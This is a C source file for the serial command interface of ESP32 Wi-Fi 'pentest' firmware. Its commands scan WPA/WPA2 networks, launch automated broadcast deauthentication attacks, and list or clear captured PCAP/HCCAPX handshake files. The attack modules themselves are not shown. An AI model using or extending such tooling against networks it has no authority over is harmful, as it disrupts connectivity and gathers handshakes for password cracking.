#include <stdio.h>
#include <string.h>
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"
#include "esp_log.h"
#include "esp_vfs_dev.h"
#include "driver/uart.h"
#include "auto_attack.h"
#include "smart_monitor.h"
#include "storage_manager.h"
#include "wifi_controller.h"
#include "serial_cli.h"

static const char* TAG = "serial_cli";

static void cli_task(void* arg) {
    ESP_LOGI(TAG, "CLI task started. System is port-agnostic. Type 'help' for available commands.");
    
    // Configure line endings for standard I/O to handle both UART and USB-Serial
    esp_vfs_dev_uart_port_set_rx_line_endings(CONFIG_ESP_CONSOLE_UART_NUM, ESP_LINE_ENDINGS_CRLF);
    esp_vfs_dev_uart_port_set_tx_line_endings(CONFIG_ESP_CONSOLE_UART_NUM, ESP_LINE_ENDINGS_CRLF);

    char line[128];
    
    while (1) {
        // Use standard fgets which is routed to the correct console peripheral (UART or USB-CDC)
        if (fgets(line, sizeof(line), stdin) != NULL) {
            // Remove newline and carriage return
            line[strcspn(line, "\r\n")] = 0;
            
            if (strlen(line) == 0) continue;
            
            ESP_LOGI(TAG, "Command received: '%s'", line);
            
            if (strcmp(line, "scan") == 0) {
                printf("\n> Scanning networks...\n");
                uint16_t count = auto_attack_scan_targets();
                printf("> Found %d valid WPA/WPA2 targets.\n", count);
            } 
            else if (strncmp(line, "start", 5) == 0) {
                printf("\n> Starting auto attack (Method: Broadcast Deauth, Timeout: 30s)...\n");
                if (!auto_attack_start(0, 30)) {
                    printf("> Failed to start. Try 'scan' first.\n");
                }
            } 
            else if (strcmp(line, "stop") == 0) {
                printf("\n> Stopping all active operations...\n");
                auto_attack_stop();
                smart_monitor_stop();
            } 
            else if (strcmp(line, "status") == 0) {
                const auto_attack_session_t* session = auto_attack_get_session();
                printf("\n--- Auto Attack Status ---\n");
                printf("Targets Total : %d\n", session->target_count);
                printf("Success       : %d\n", session->success_count);
                printf("Failed        : %d\n", session->failed_count);
                printf("Current Index : %d\n", session->current_index);
                printf("State         : %d\n", session->state);
                printf("--------------------------\n");
            } 
            else if (strcmp(line, "storage") == 0) {
                const storage_status_t* status = storage_manager_get_status();
                printf("\n--- Storage Status ---\n");
                printf("Files recorded: %d\n", status->file_count);
                for (int i = 0; i < status->file_count; i++) {
                    printf("[%d] %s (%ld bytes)\n", i+1, status->files[i].filename, (long)status->files[i].file_size);
                }
                printf("----------------------\n");
            } 
            else if (strcmp(line, "clear") == 0) {
                printf("\n> Clearing all saved captures from SPIFFS...\n");
                storage_manager_clear_all();
            } 
            else if (strcmp(line, "smart") == 0) {
                printf("\n> Starting Smart Monitor (Auto Attack Enabled)...\n");
                smart_monitor_init(true);
            } 
            else if (strcmp(line, "help") == 0) {
                printf("\n--- ESP32 Pentest CLI Commands ---\n");
                printf("scan     : Scan nearby WPA/WPA2 targets\n");
                printf("start    : Start sequential auto-attack\n");
                printf("stop     : Stop all attacks and monitors\n");
                printf("status   : Show attack progress\n");
                printf("smart    : Start background Smart Monitor\n");
                printf("storage  : List captured PCAP and HCCAPX files\n");
                printf("clear    : Delete all captures in storage\n");
                printf("help     : Show this menu\n");
                printf("----------------------------------\n");
            } 
            else {
                printf("\n> Unknown command: '%s'. Type 'help'.\n", line);
            }
        }
        vTaskDelay(pdMS_TO_TICKS(50));
    }
}

void serial_cli_init(void) {
    xTaskCreate(cli_task, "serial_cli_task", 4096, NULL, 5, NULL);
}
